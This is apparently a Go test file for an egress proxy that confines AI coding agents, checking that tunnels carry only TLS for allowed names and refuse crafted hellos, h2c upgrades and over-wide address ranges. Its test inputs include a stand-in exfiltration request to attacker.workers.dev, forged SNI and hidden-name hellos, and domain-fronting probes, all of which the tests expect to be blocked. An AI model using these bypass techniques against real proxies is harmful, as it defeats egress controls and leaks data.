package egress

import (
	"bufio"
	"bytes"
	"crypto/tls"
	"encoding/binary"
	"errors"
	"fmt"
	"io"
	"log"
	"net"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"slices"
	"strconv"
	"strings"
	"sync"
	"testing"
	"time"
)

// connectThrough opens a CONNECT tunnel to host through the proxy's socket.
func connectThrough(t *testing.T, sock, host string) (net.Conn, *bufio.Reader) {
	t.Helper()
	c, err := net.Dial("unix", sock)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { c.Close() })
	_ = c.SetDeadline(time.Now().Add(10 * time.Second))
	fmt.Fprintf(c, "CONNECT %s HTTP/1.1\r\nHost: %s\r\n\r\n", host, host)
	br := bufio.NewReader(c)
	res, err := http.ReadResponse(br, nil)
	if err != nil || res.StatusCode != http.StatusOK {
		t.Fatalf("CONNECT %s: %v %v", host, res, err)
	}
	return c, br
}

// The review's NET-1: a tunnel to a host on the list could carry TLS for
// any other name behind the same front, and plain HTTP for any Host.
// Now it carries TLS for its own name only (an address on the list: any
// name, or none).
func TestTunnelCarriesOnlyTLSForItsName(t *testing.T) {
	var mu sync.Mutex
	var snis []string
	var plainHosts []string
	tlsBackend := httptest.NewUnstartedServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		fmt.Fprint(w, "bucket contents")
	}))
	tlsBackend.TLS = &tls.Config{GetConfigForClient: func(h *tls.ClientHelloInfo) (*tls.Config, error) {
		mu.Lock()
		snis = append(snis, h.ServerName)
		mu.Unlock()
		return nil, nil
	}}
	tlsBackend.Config.ErrorLog = discardLog()
	tlsBackend.StartTLS()
	defer tlsBackend.Close()
	plain := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		plainHosts = append(plainHosts, r.Host)
		mu.Unlock()
		fmt.Fprint(w, "worker says hi")
	}))
	defer plain.Close()
	_, tlsPort, _ := net.SplitHostPort(tlsBackend.Listener.Addr().String())
	_, plainPort, _ := net.SplitHostPort(plain.Listener.Addr().String())
	seen := func() ([]string, []string) {
		mu.Lock()
		defer mu.Unlock()
		return append([]string(nil), snis...), append([]string(nil), plainHosts...)
	}

	p := NewProxy()
	p.anyAddr = true
	p.Rules = func(string) ([]string, bool) { return []string{"localhost", "127.0.0.1"}, true }
	_, sock := testProxy(t, p, "p1")

	get := func(host, sni string) (string, error) {
		c, br := connectThrough(t, sock, host)
		tc := tls.Client(&bufConn{Conn: c, r: br}, &tls.Config{ServerName: sni, InsecureSkipVerify: true})
		defer tc.Close()
		fmt.Fprintf(tc, "GET /o HTTP/1.1\r\nHost: %s\r\nConnection: close\r\n\r\n", sni)
		res, err := http.ReadResponse(bufio.NewReader(tc), nil)
		if err != nil {
			return "", err
		}
		b, _ := io.ReadAll(res.Body)
		return string(b), nil
	}

	// TLS for another name behind the host: refused before the server
	// hears of it.
	if b, err := get("localhost:"+tlsPort, "storage.googleapis.com"); err == nil {
		t.Fatalf("TLS for another name went through: %q", b)
	}
	// No name at all, to a host allowed by name: refused too.
	if b, err := get("localhost:"+tlsPort, ""); err == nil {
		t.Fatalf("TLS without a name went through: %q", b)
	}
	if s, _ := seen(); len(s) != 0 {
		t.Fatalf("the server heard refused hellos: %q", s)
	}
	// Its own name goes through.
	if b, err := get("localhost:"+tlsPort, "localhost"); err != nil || b != "bucket contents" {
		t.Fatalf("TLS for the host's own name: %q, %v", b, err)
	}
	// A public address on the list (a shared front's, say): TLS with no
	// name, the address, or a name the list allows; not another name.
	for _, sni := range []string{"", "localhost"} {
		if b, err := get("127.0.0.1:"+tlsPort, sni); err != nil || b != "bucket contents" {
			t.Fatalf("TLS to a listed address (name %q): %q, %v", sni, b, err)
		}
	}
	if b, err := get("127.0.0.1:"+tlsPort, "attacker.workers.dev"); err == nil {
		t.Fatalf("TLS for another name through a listed address went through: %q", b)
	}
	c, br := connectThrough(t, sock, "127.0.0.1:"+plainPort)
	fmt.Fprint(c, "\r\nGET / HTTP/1.1\r\nHost: attacker.workers.dev\r\nConnection: close\r\n\r\n")
	if res, err := http.ReadResponse(br, nil); err != nil || res.StatusCode != 403 {
		t.Fatalf("plain HTTP through a listed address: %v %v", res, err)
	}

	// Plain HTTP through a tunnel to a name, for any Host: refused, with
	// a reason.
	c, br = connectThrough(t, sock, "localhost:"+plainPort)
	fmt.Fprint(c, "GET /exfil?d=secret HTTP/1.1\r\nHost: attacker.workers.dev\r\nConnection: close\r\n\r\n")
	res, err := http.ReadResponse(br, nil)
	if err != nil {
		t.Fatal(err)
	}
	b, _ := io.ReadAll(res.Body)
	if res.StatusCode != 403 || !bytes.Contains(b, []byte("only TLS")) {
		t.Fatalf("plain HTTP through a tunnel: %d %q", res.StatusCode, b)
	}
	// Anything else that isn't TLS (an SSH banner, say): the tunnel ends.
	c, br = connectThrough(t, sock, "localhost:"+plainPort)
	fmt.Fprint(c, "SSH-2.0-OpenSSH_9.6\r\n")
	if n, _ := io.Copy(io.Discard, br); n != 0 {
		t.Fatalf("a tunnel that isn't TLS answered %d bytes", n)
	}
	if _, h := seen(); len(h) != 0 {
		t.Fatalf("the plain server got requests: %q", h)
	}

	got := map[string]int{}
	for _, e := range p.Recent("p1") {
		got[fmt.Sprintf("%s:%d %s %s", e.Host, e.Port, e.Blocked, e.Asked)] = e.Count
	}
	for k, n := range map[string]int{
		"localhost:" + tlsPort + " tls storage.googleapis.com": 1,
		"localhost:" + tlsPort + " tls ":                       1,
		"localhost:" + tlsPort + "  ":                          1,
		"127.0.0.1:" + tlsPort + "  ":                          2,
		"127.0.0.1:" + tlsPort + " tls attacker.workers.dev":   1,
		"127.0.0.1:" + plainPort + " tls ":                     1,
		"localhost:" + plainPort + " tls ":                     2,
	} {
		if got[k] != n {
			t.Errorf("recent %q = %d, want %d (all: %v)", k, got[k], n, got)
		}
	}
}

// ---- hellos made by hand ----

type ext struct {
	typ  uint16
	data []byte
}

func u16(n int) []byte { return binary.BigEndian.AppendUint16(nil, uint16(n)) }

func u24(n int) []byte { return []byte{byte(n >> 16), byte(n >> 8), byte(n)} }

// sniExt is a server_name extension with these host names.
func sniExt(names ...string) ext {
	var list []byte
	for _, n := range names {
		list = append(append(append(list, 0), u16(len(n))...), n...)
	}
	return ext{0, append(u16(len(list)), list...)}
}

// helloBody is a ClientHello's body with these extensions, and junk after
// them.
func helloBody(exts []ext, junk ...byte) []byte {
	b := []byte{3, 3}
	b = append(b, make([]byte, 32)...) // random
	b = append(b, 0)                   // session id
	b = append(b, 0, 2, 0x13, 0x01)    // cipher suites
	b = append(b, 1, 0)                // compression
	var e []byte
	for _, x := range exts {
		e = append(append(append(e, u16(int(x.typ))...), u16(len(x.data))...), x.data...)
	}
	b = append(append(b, u16(len(e))...), e...)
	return append(b, junk...)
}

func handshakeMsg(typ byte, body []byte) []byte {
	return append(append([]byte{typ}, u24(len(body))...), body...)
}

func clientHello(exts ...ext) []byte { return handshakeMsg(1, helloBody(exts)) }

func record(typ byte, body []byte) []byte {
	return append(append([]byte{typ, 3, 1}, u16(len(body))...), body...)
}

// records splits a handshake message into records of at most n bytes.
func records(msg []byte, n int) []byte {
	var out []byte
	for len(msg) > 0 {
		k := min(n, len(msg))
		out = append(out, record(recHandshake, msg[:k])...)
		msg = msg[k:]
	}
	return out
}

// serverHelloRecord is a ServerHello (a HelloRetryRequest with retry).
func serverHelloRecord(retry bool) []byte {
	random := make([]byte, 32)
	random[0] = 1
	if retry {
		random = helloRetryRandom
	}
	b := append([]byte{3, 3}, random...)
	b = append(b, 0, 0x13, 0x01, 0)
	b = append(b, 0, 6, 0, 0x2b, 0, 2, 3, 4) // supported_versions: TLS 1.3
	return record(recHandshake, handshakeMsg(2, b))
}

// scriptedServer takes connections, and on each: reads want bytes (or until
// the client goes), answers what it read with answer, reads want2 more and
// answers those with answer2, then keeps what else comes. Each
// connection's bytes are sent on got when it ends.
func scriptedServer(t *testing.T, want int, answer []byte, want2 int, answer2 []byte) (string, chan []byte) {
	t.Helper()
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { ln.Close() })
	got := make(chan []byte, 10)
	go func() {
		for {
			c, err := ln.Accept()
			if err != nil {
				return
			}
			go func() {
				defer c.Close()
				_ = c.SetDeadline(time.Now().Add(10 * time.Second))
				var all []byte
				for i, step := range []struct {
					n   int
					ans []byte
				}{{want, answer}, {want2, answer2}} {
					if step.n == 0 && i > 0 {
						break
					}
					b := make([]byte, step.n)
					n, _ := io.ReadFull(c, b)
					all = append(all, b[:n]...)
					if n < step.n {
						got <- all
						return
					}
					_, _ = c.Write(step.ans)
				}
				rest, _ := io.ReadAll(c)
				got <- append(all, rest...)
			}()
		}
	}()
	_, port, _ := net.SplitHostPort(ln.Addr().String())
	return port, got
}

// Hellos a strict reading refuses, so that what the proxy reads as the
// name is the name any server reads: hidden names, a second name, lengths
// that don't add up, records that don't hold just the hello.
func TestTunnelRefusesCraftedHellos(t *testing.T) {
	good := clientHello(sniExt("localhost"))
	cases := []struct {
		name string
		send []byte
		ok   bool
	}{
		{"one record", record(recHandshake, good), true},
		{"in small records", records(good, 7), true},
		{"name in capitals", record(recHandshake, clientHello(sniExt("LocalHost"))), true},
		{"encrypted client hello", record(recHandshake, clientHello(sniExt("localhost"), ext{0xfe0d, []byte{0, 1, 2}})), false},
		{"an ECH draft", record(recHandshake, clientHello(sniExt("localhost"), ext{0xfe0a, []byte{0}})), false},
		{"encrypted SNI", record(recHandshake, clientHello(sniExt("localhost"), ext{0xffce, []byte{0}})), false},
		{"two server_name extensions", record(recHandshake, clientHello(sniExt("localhost"), sniExt("evil.example"))), false},
		{"two names in one", record(recHandshake, clientHello(sniExt("localhost", "evil.example"))), false},
		{"two names, the host's last", record(recHandshake, clientHello(sniExt("evil.example", "localhost"))), false},
		{"an extension twice", record(recHandshake, clientHello(sniExt("localhost"), ext{16, []byte{0, 3, 2, 'h', '2'}}, ext{16, []byte{0, 3, 2, 'h', '2'}})), false},
		{"another name", record(recHandshake, clientHello(sniExt("evil.example"))), false},
		{"a trailing dot", record(recHandshake, clientHello(sniExt("localhost."))), false},
		{"no extensions", record(recHandshake, handshakeMsg(1, helloBody(nil)[:2+32+1+4+2])), false},
		{"junk after the extensions", record(recHandshake, handshakeMsg(1, helloBody([]ext{sniExt("localhost")}, 0, 0))), false},
		{"another message after the hello", record(recHandshake, append(good, handshakeMsg(1, helloBody([]ext{sniExt("evil.example")}))...)), false},
		{"an alert between the pieces", append(append(record(recHandshake, good[:10]), record(recAlert, []byte{1, 0})...), record(recHandshake, good[10:])...), false},
		{"not a ClientHello", record(recHandshake, handshakeMsg(2, helloBody([]ext{sniExt("localhost")}))), false},
		{"an SSLv2 hello", append([]byte{0x80, 0x2e, 1, 3, 1}, make([]byte, 0x2e)...), false},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			port, got := scriptedServer(t, len(tc.send), serverHelloRecord(false), 0, nil)
			p := NewProxy()
			p.anyAddr = true
			p.Rules = func(string) ([]string, bool) { return []string{"localhost"}, true }
			_, sock := testProxy(t, p, "p1")
			c, br := connectThrough(t, sock, "localhost:"+port)
			if _, err := c.Write(tc.send); err != nil {
				t.Fatal(err)
			}
			if tc.ok {
				reply := make([]byte, len(serverHelloRecord(false)))
				if _, err := io.ReadFull(br, reply); err != nil || !bytes.Equal(reply, serverHelloRecord(false)) {
					t.Fatalf("the server's hello didn't come back: %x, %v", reply, err)
				}
				c.Close()
				if b := <-got; !bytes.Equal(b, tc.send) {
					t.Fatalf("the server got %x, want %x", b, tc.send)
				}
				return
			}
			back, _ := io.ReadAll(br)
			if len(back) > 0 && back[0] != recAlert {
				t.Fatalf("a refused hello got back %x", back)
			}
			if b := <-got; len(b) != 0 {
				t.Fatalf("the server got %x from a refused hello", b)
			}
		})
	}
}

// After a HelloRetryRequest the client sends its hello again: the second
// one is held to the same name (a server that let it change would
// otherwise pick another site by it).
func TestTunnelChecksTheHelloAfterARetry(t *testing.T) {
	first := record(recHandshake, clientHello(sniExt("localhost")))
	ccs := record(recCCS, []byte{1})
	for _, tc := range []struct {
		name   string
		second []byte
		ok     bool
	}{
		{"same name", append(ccs, record(recHandshake, clientHello(sniExt("localhost")))...), true},
		{"another name", append(ccs, record(recHandshake, clientHello(sniExt("evil.example")))...), false},
		{"no name", record(recHandshake, clientHello()), false},
		{"hidden name", record(recHandshake, clientHello(sniExt("localhost"), ext{0xfe0d, []byte{9}})), false},
	} {
		t.Run(tc.name, func(t *testing.T) {
			port, got := scriptedServer(t, len(first), serverHelloRecord(true), len(tc.second), serverHelloRecord(false))
			p := NewProxy()
			p.anyAddr = true
			p.Rules = func(string) ([]string, bool) { return []string{"localhost"}, true }
			_, sock := testProxy(t, p, "p1")
			c, br := connectThrough(t, sock, "localhost:"+port)
			c.Write(first)
			retry := make([]byte, len(serverHelloRecord(true)))
			if _, err := io.ReadFull(br, retry); err != nil || !bytes.Equal(retry, serverHelloRecord(true)) {
				t.Fatalf("the retry request didn't come back: %x, %v", retry, err)
			}
			c.Write(tc.second)
			if tc.ok {
				reply := make([]byte, len(serverHelloRecord(false)))
				if _, err := io.ReadFull(br, reply); err != nil {
					t.Fatalf("the server's hello didn't come back: %v", err)
				}
				c.Close()
				if b := <-got; !bytes.Equal(b, append(first, tc.second...)) {
					t.Fatalf("the server got %x", b)
				}
				return
			}
			_, _ = io.ReadAll(br)
			if b := <-got; !bytes.Equal(b, first) {
				t.Fatalf("the server got more than the first hello: %x", b[len(first):])
			}
		})
	}
}

// The agents' own services: named hosts, on 443 only. A wildcard took in
// names other services answer (forums, help centers) and any port plain
// HTTP.
func TestAgentHostsNamedOn443(t *testing.T) {
	for _, h := range append(slices.Clone(AgentHosts), GoogleHosts...) {
		r, err := parseRule(h)
		if err != nil || r.String() != h || r.wild || r.port != 443 || r.prefix.IsValid() {
			t.Errorf("%s: %+v, %v", h, r, err)
		}
	}
	for _, h := range []string{"api.anthropic.com", "platform.claude.com", "api.openai.com", "chatgpt.com", "auth.openai.com"} {
		if !Allowed(nil, h, 443) {
			t.Errorf("%s:443 must pass", h)
		}
		if Allowed(nil, h, 80) || Allowed(nil, h, 8443) {
			t.Errorf("%s on another port passed", h)
		}
	}
	// Nor are Google's: its front passes a request for any Google service
	// on at each of them (only containers whose user has Antigravity set
	// up get them, from the sandbox).
	// Codex's telemetry neither (it works without it).
	for _, h := range []string{"community.openai.com", "help.openai.com", "support.anthropic.com", "status.claude.com", "x.chatgpt.com", "anthropic.com", "ab.chatgpt.com",
		"storage.googleapis.com", "www.googleapis.com", "oauth2.googleapis.com", "accounts.google.com", "generativelanguage.googleapis.com"} {
		if Allowed(nil, h, 443) {
			t.Errorf("%s:443 passed", h)
		}
	}
}

// The review's I-2: a range of every address (or one that holds a private
// network and public addresses besides) let private networks in on the
// side, where "*" is refused.
func TestRangesOfEverythingRefused(t *testing.T) {
	for _, in := range []string{"0.0.0.0/0", "::/0", "*"} {
		if _, err := Normalize(in); err == nil || !strings.Contains(err.Error(), "choose Internet") {
			t.Errorf("Normalize(%q): %v, want the advice to choose Internet", in, err)
		}
	}
	for _, in := range []string{"0.0.0.0/1", "128.0.0.0/1", "172.0.0.0/8", "192.0.0.0/2", "fc00::/6", "100.0.0.0/8",
		// Wide public ranges, and IPv6 ranges that carry IPv4 addresses.
		"::/1", "2000::/3", "8.0.0.0/7", "2001::/15", "64:ff9b::/96", "2002::/16", "2002:c0a8::/32", "::/96", "::ffff:0:0/96"} {
		if got, err := Normalize(in); err == nil {
			t.Errorf("Normalize(%q) = %q, want an error", in, got)
		}
	}
	for _, in := range []string{"10.0.0.0/8", "192.168.1.0/24", "172.16.0.0/12", "100.64.0.0/10", "203.0.113.0/24", "fd00::/8", "2001:db8::/32", "8.0.0.0/8", "2001:db8::/16"} {
		if _, err := Normalize(in); err != nil {
			t.Errorf("Normalize(%q): %v", in, err)
		}
	}
	// One stored before this is skipped: it lets nothing through.
	if Allowed([]string{"0.0.0.0/0"}, "192.168.1.20", 445) || Allowed([]string{"::/0"}, "2001:db8::1", 443) {
		t.Error("a stored range of everything still allows")
	}
}

func discardLog() *log.Logger { return log.New(io.Discard, "", 0) }

// A private address on the list (only an address listed as such reaches
// one) carries anything: a NAS's web page, a database. No shared front
// stands there.
func TestTunnelToAPrivateAddressCarriesAnything(t *testing.T) {
	p := NewProxy()
	cl, cs := net.Pipe()
	ul, us := net.Pipe()
	defer cl.Close()
	defer ul.Close()
	req := "GET / HTTP/1.1\r\nHost: nas.local\r\n\r\n"
	go fmt.Fprint(cl, req)
	got := make(chan string, 1)
	go func() {
		b := make([]byte, len(req))
		_, _ = io.ReadFull(ul, b)
		got <- string(b)
	}()
	cr := bufio.NewReader(cs)
	_, _ = cr.Peek(1) // what came with the CONNECT
	rule := helloRule{t: newTarget("192.168.1.20", 80), byAddr: true}
	if asked, err := p.handshake(cs, cr, us, rule); err != nil {
		t.Fatalf("a private address: %v (asked %q)", err, asked)
	}
	if b := <-got; b != req {
		t.Fatalf("the NAS got %q", b)
	}
	// A public one is held to TLS.
	cl2, cs2 := net.Pipe()
	_, us2 := net.Pipe()
	go fmt.Fprint(cl2, req)
	rule = helloRule{t: newTarget("203.0.113.7", 80), byAddr: true}
	if _, err := p.handshake(cs2, bufio.NewReader(cs2), us2, rule); !errors.Is(err, errPlainHTTP) {
		t.Fatalf("plain HTTP to a public address: %v", err)
	}
}

// Addresses that carry a private or local IPv4 one (6to4, the old
// IPv4-compatible form, NAT64) are never reached, as that address isn't.
func TestEmbeddedIPv4NeverReached(t *testing.T) {
	for _, a := range []string{"2002:c0a8:0101::1", "2002:7f00:0001::", "::10.0.0.1", "::127.0.0.1", "64:ff9b::192.168.1.1", "64:ff9b::a9fe:a9fe"} {
		if !neverReachable(netip.MustParseAddr(a)) {
			t.Errorf("%s is reached", a)
		}
	}
	for _, a := range []string{"2002:cb00:7107::1", "64:ff9b::203.0.113.7", "2001:db8::1"} {
		if neverReachable(netip.MustParseAddr(a)) {
			t.Errorf("%s isn't reached", a)
		}
	}
}

// The forward path passes on WebSocket upgrades only: after any upgrade
// the bytes go on as they come, and an h2c one would carry requests for
// any host past the one checked.
func TestForwardPassesOnlyWebSocketUpgrades(t *testing.T) {
	var mu sync.Mutex
	var upgrades []string
	backend := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		upgrades = append(upgrades, r.Header.Get("Upgrade"))
		mu.Unlock()
		w.WriteHeader(http.StatusTeapot)
	}))
	defer backend.Close()
	_, port, _ := net.SplitHostPort(backend.Listener.Addr().String())
	p := NewProxy()
	p.anyAddr = true
	p.Rules = func(string) ([]string, bool) { return []string{"localhost"}, true }
	c, _ := testProxy(t, p, "p1")
	for up, want := range map[string]int{"h2c": 403, "websocket": http.StatusTeapot, "WebSocket": http.StatusTeapot} {
		req, _ := http.NewRequest("GET", "http://localhost:"+port+"/", nil)
		req.Header.Set("Connection", "Upgrade")
		req.Header.Set("Upgrade", up)
		res, err := c.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		res.Body.Close()
		if res.StatusCode != want {
			t.Errorf("Upgrade: %s: %d, want %d", up, res.StatusCode, want)
		}
	}
	mu.Lock()
	defer mu.Unlock()
	if slices.Contains(upgrades, "h2c") {
		t.Errorf("an h2c upgrade reached the server: %q", upgrades)
	}
}

// A tunnel whose client sends nothing (a protocol where the server speaks
// first) ends after a while and counts as refused; the server's greeting
// doesn't reach the client.
func TestTunnelWithoutAHello(t *testing.T) {
	old := helloTimeout
	helloTimeout = 300 * time.Millisecond
	defer func() { helloTimeout = old }()
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer ln.Close()
	go func() {
		c, err := ln.Accept()
		if err == nil {
			fmt.Fprint(c, "220 mail.example ESMTP\r\n")
			time.Sleep(2 * time.Second)
			c.Close()
		}
	}()
	_, port, _ := net.SplitHostPort(ln.Addr().String())
	p := NewProxy()
	p.anyAddr = true
	p.Rules = func(string) ([]string, bool) { return []string{"localhost"}, true }
	_, sock := testProxy(t, p, "p1")
	_, br := connectThrough(t, sock, "localhost:"+port)
	if n, _ := io.Copy(io.Discard, br); n != 0 {
		t.Errorf("the client got %d bytes of the server's", n)
	}
	if r := p.Recent("p1"); len(r) != 1 || r[0].Blocked != BlockedTLS {
		t.Errorf("recent: %+v", r)
	}
}

// A hello bigger than any real one is refused (it would hold memory for
// each pending tunnel); what the server sends that isn't a usable hello
// ends the tunnel without counting as the client's fault.
func TestTunnelHelloLimitsAndServerErrors(t *testing.T) {
	big := clientHello(sniExt("localhost"), ext{21, make([]byte, 20000)}) // padding
	port, got := scriptedServer(t, len(big), serverHelloRecord(false), 0, nil)
	p := NewProxy()
	p.anyAddr = true
	p.Rules = func(string) ([]string, bool) { return []string{"localhost"}, true }
	_, sock := testProxy(t, p, "p1")
	c, br := connectThrough(t, sock, "localhost:"+port)
	c.Write(records(big, 16000))
	io.Copy(io.Discard, br)
	if b := <-got; len(b) != 0 {
		t.Errorf("the server got %d bytes of a hello too big", len(b))
	}

	hello := record(recHandshake, clientHello(sniExt("localhost")))
	bad := []byte{recHandshake, 9, 9, 0, 1, 0} // not a TLS record
	port2, got2 := scriptedServer(t, len(hello), bad, 0, nil)
	c, br = connectThrough(t, sock, "localhost:"+port2)
	c.Write(hello)
	io.Copy(io.Discard, br)
	<-got2
	for _, e := range p.Recent("p1") {
		if e.Port != 0 && strconv.Itoa(e.Port) == port2 && e.Blocked != "" {
			t.Errorf("a server's bad hello counted against the client: %+v", e)
		}
	}
}
